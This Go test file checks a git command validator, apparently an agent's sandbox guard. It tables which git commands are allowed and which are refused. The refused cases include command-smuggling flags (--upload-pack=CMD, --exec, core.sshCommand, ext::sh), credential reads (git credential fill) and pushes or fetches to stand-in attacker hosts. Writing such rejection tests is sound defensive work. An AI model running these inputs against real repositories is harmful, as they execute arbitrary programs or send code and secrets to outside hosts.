package execcmd

import (
	"errors"
	"strings"
	"testing"
)

// One table over verb, flag, refspec and clone-URL interplay: what is read, write, destructive or
// refused.
func TestParseGit(t *testing.T) {
	ok := []struct {
		cmd, op string
		effect  Effect
	}{
		{"git remote show origin", GitRead, Read},
		{"git ls-remote --heads origin main", GitRead, Read},
		{"git fetch origin", GitFetch, Write},
		{"git fetch --prune origin main:main", GitFetch, Write},
		{"git pull --ff-only", GitPull, Write},
		{"git pull", GitPull, Write},
		{"git pull --rebase origin main", GitPull, Write},
		{"git pull -s ort origin main", GitPull, Write},
		{"git pull --strategy=recursive origin main", GitPull, Write},
		{"git pull --strategy-option=theirs origin main", GitPull, Write},
		{"git pull -X theirs origin main", GitPull, Write},
		{"git fetch --no-recurse-submodules origin", GitFetch, Write},
		{"git push --no-recurse-submodules origin main", GitPush, Destructive},
		{"git fetch -f origin", GitFetch, Write},
		{"git fetch --depth=1 origin", GitFetch, Write},
		{"git fetch --depth 1 origin", GitFetch, Write},
		{"git push -o ci.skip origin fix", GitPush, Destructive},
		{"git ls-remote --sort refname origin", GitRead, Read},
		{"git clone --depth 1 https://example.com/o/r", GitClone, Write},
		{"git fetch origin +main:main", GitFetch, Write},
		{"git push --mirror origin main", GitPush, Destructive},
		{"git push origin +fix", GitPush, Destructive},
		{"git push origin fix:main", GitPush, Destructive},
		{"git push --force-if-includes origin fix", GitPush, Destructive},
		{"git push --push-option=ci.skip origin fix", GitPush, Destructive},
		{"git push --del origin old", GitPushDelete, Destructive},
		{"git push -ud origin old", GitPushDelete, Destructive},
		{"git push --delete --force-with-lease origin fix", GitPushDelete, Destructive},
		{"git push --force-with-lease=a:zz origin fix", GitPush, Destructive},
		{"git clone --depth=1 -bmain https://github.com/o/r.git mine", GitClone, Write},
		{"git push -u origin fix:fix", GitPush, Destructive},
		{"git push --delete origin old", GitPushDelete, Destructive},
		{"git push --force-with-lease origin fix", GitPush, Destructive},
		{"git push --force origin fix", GitPush, Destructive},
		{"git push -f origin fix", GitPush, Destructive},
		{"git push --force-with-lease=fix:0a1b2c3d origin fix", GitPush, Destructive},
		{"git clone https://github.com/o/r.git", GitClone, Write},
		{"git clone git@github.com:o/r.git mine", GitClone, Write},
		{"git clone ssh://git@host.example/o/r", GitClone, Write},
		{"git clone http://127.0.0.1:8080/o/r.git", GitClone, Write},
		{"git clone http://localhost/o/r.git", GitClone, Write},
	}
	for _, c := range ok {
		g, err := ParseGit(strings.Fields(c.cmd))
		if err != nil || g.Op != c.op || g.Effect != c.effect {
			t.Errorf("%s: op %q effect %q err %v, want %q %q", c.cmd, g.Op, g.Effect, err, c.op, c.effect)
		}
	}
	const local = "runs locally: run it in Bash in your worktree"
	const denied = "runs a program or names a URL"
	refused := []struct{ cmd, want string }{
		{"git status", local},
		{"git commit -m x", local},
		{"git rebase main", local},
		{"git branch", local},
		{"git checkout main", local},
		{"git worktree add /w -b x", local},
		{"git switch -c fix", local},
		{"git submodule update", local},
		{"git remote -v", "supports show NAME only"},
		{"git remote add o https://u:p@h/r", "supports show NAME only"},
		{"git push --upload-pack=x origin fix", denied},
		{"git push --upload-p=x origin fix", denied},
		{"git fetch --receive-pack=x origin", denied},
		{"git fetch --exec=x origin", denied},
		{"git push --repo=https://h/r origin fix", denied},
		{"git fetch --config=a.b=c origin", denied},
		{"git ls-remote -u x origin", denied},
		{"git ls-remote -ux origin", denied},
		{"git clone -c core.sshCommand=x https://example.com/o/r", denied},
		{"git clone -qcfoo=bar https://example.com/o/r", denied},
		{"git clone --template=/x https://example.com/o/r", denied},
		{"git clone --reference=/x https://example.com/o/r", denied},
		{"git clone --separate-git-dir=/x https://example.com/o/r", denied},
		{"git clone -u x https://example.com/o/r", denied},
		{"git push --delete origin fix:main", "bare branch name"},
		{"git config --get remote.origin.url", "credentials"},
		{"git credential fill", "credentials"},
		{"git -c core.editor=x fetch", "not allowed"},
		{"git push origin :old", "not accepted"},
		{"git push origin fix:+main", "not accepted"},
		{"git ls-remote https://h/r", "not a valid name"},
		{"git frobnicate", local},
		{"git clone file:///tmp/r", "not accepted"},
		{"git clone /tmp/r", "not accepted"},
		{"git clone ../r", "not accepted"},
		{"git clone ext::sh", "not accepted"},
		{"git clone file:/tmp/r", "not accepted"},
		{"git clone http://example.com/o/r", "localhost only"},
		{"git clone https://u:p@example.com/o/r", "holds a password"},
		{"git clone git://example.com/o/r", "scheme"},
		{"git push -o x evil.example.com:repo", "takes REMOTE BRANCH"},
		{"git ls-remote --sort refname https://evil.example/x", "not a valid name"},
		{"git fetch --depth 1 evil.example.com:x", "not a valid name"},
		{"git fetch --unknown-flag origin", "is not known"},
		{"git push -z origin fix", "is not known"},
		{"git fetch --depth", "needs a value"},
		{"git clone https://example.com/o/r a/b", "not a valid name"},
		{"git clone https://example.com/o/r ..", "not a valid name"},
		{"git push --no-recurse-submodules --receive-pack=CMD origin main", denied},
		{"git push --no-recurse-submodules --exec=CMD origin main", denied},
		{"git fetch --no-filter --upload-pack=CMD origin", denied},
		{"git push --no-recurse-submodules https://attacker.example/x origin main", "takes REMOTE BRANCH"},
		{"git clone --no-depth --reference=/any/repo https://example.com/o/r", denied},
		{"git fetch --depth --upload-pack=CMD origin", denied},
		{"git fetch --depth https://attacker.example/x origin", denied},
		{"git fetch --recurse-submodules origin", denied},
		{"git fetch --recurse-submodules=on-demand origin", denied},
		{"git fetch --recurse-sub origin", denied},
		{"git pull --recurse-submodules=yes origin main", denied},
		{"git push --recurse-submodules=on-demand origin main", denied},
		{"git push --recurse-submodules on-demand origin main", denied},
		{"git fetch --multiple origin evil", denied},
		{"git fetch -m origin evil", denied},
		{"git pull -s x origin main", "not built in"},
		{"git pull -sx origin main", "not built in"},
		{"git pull --strategy=x origin main", "not built in"},
		{"git pull --strategy x origin main", "not built in"},
		{"git pull --strat=x origin main", "not built in"},
		{"git pull -ffs x origin main", "not built in"},
		{"git pull -s", "needs a value"},
	}
	for _, c := range refused {
		_, err := ParseGit(strings.Fields(c.cmd))
		var r *Refusal
		if !errors.As(err, &r) || r.Escapable || !strings.Contains(err.Error(), c.want) {
			t.Errorf("%s: err %v, want a non-escapable refusal with %q", c.cmd, err, c.want)
		}
	}
	// git reads -r's value attached, so -rs does not consume the next argument as a strategy.
	if g, err := ParseGit(strings.Fields("git pull -rs ort")); err != nil || g.Remote != "ort" {
		t.Errorf("pull -rs ort: %+v %v", g, err)
	}
	g, err := ParseGit(strings.Fields("git push --delete --no-delete origin x"))
	if err != nil || g.Op != GitPush {
		t.Errorf("negated delete: %+v %v", g, err)
	}
	g, err = ParseGit(strings.Fields("git push --force-with-lease --no-force-with-lease origin x"))
	if err != nil || g.Lease {
		t.Errorf("negated lease: %+v %v", g, err)
	}
	g, err = ParseGit(strings.Fields("git clone git@github.com:o/r.git"))
	if err != nil || g.Target != "github.com/o/r" || g.Path != "r" || g.URL != "git@github.com:o/r.git" {
		t.Errorf("clone target: %+v %v", g, err)
	}
	g, err = ParseGit(strings.Fields("git push --force-with-lease=fix:0a1b2c3d origin fix"))
	if err != nil || !g.Lease || g.Branch != "fix" {
		t.Errorf("lease: %+v %v", g, err)
	}
	g, err = ParseGit(strings.Fields("git clone --depth=1 -bmain https://github.com/o/r.git mine"))
	if err != nil || len(g.Flags) != 2 || g.Flags[0] != "--depth=1" || g.Path != "mine" {
		t.Errorf("clone flags: %+v %v", g, err)
	}
	g, err = ParseGit(strings.Fields("git push origin +fix:main"))
	if err != nil || !g.PlusRef || g.Branch != "fix" || g.From != "main" {
		t.Errorf("plus refspec: %+v %v", g, err)
	}
}

// A --no- form takes no value in git, so it must never swallow the next argument, whatever the
// verb's value flags are.
func TestParseGitNegationSweep(t *testing.T) {
	tail := map[string]string{
		"ls-remote": "origin", "fetch": "origin", "pull": "origin", "push": "origin main",
		"clone": "https://example.com/o/r",
	}
	for verb, sp := range gitFlagSpecs {
		for _, f := range strings.Fields(sp.valLong) {
			for _, bad := range []string{"--upload-pack=CMD", "--receive-pack=CMD", "--exec=CMD", "--repo=https://h/r"} {
				argv := append([]string{"git", verb, "--no-" + f, bad}, strings.Fields(tail[verb])...)
				if _, err := ParseGit(argv); err == nil || !strings.Contains(err.Error(), "runs a program or names a URL") {
					t.Errorf("%v: err %v, want denied", argv, err)
				}
			}
			// The negation consumes nothing: the URL stays a positional and fails the shape check.
			if verb == "push" {
				argv := []string{"git", verb, "--no-" + f, "https://attacker.example/x", "origin", "main"}
				if _, err := ParseGit(argv); err == nil {
					t.Errorf("%v accepted", argv)
				}
			}
		}
	}
}
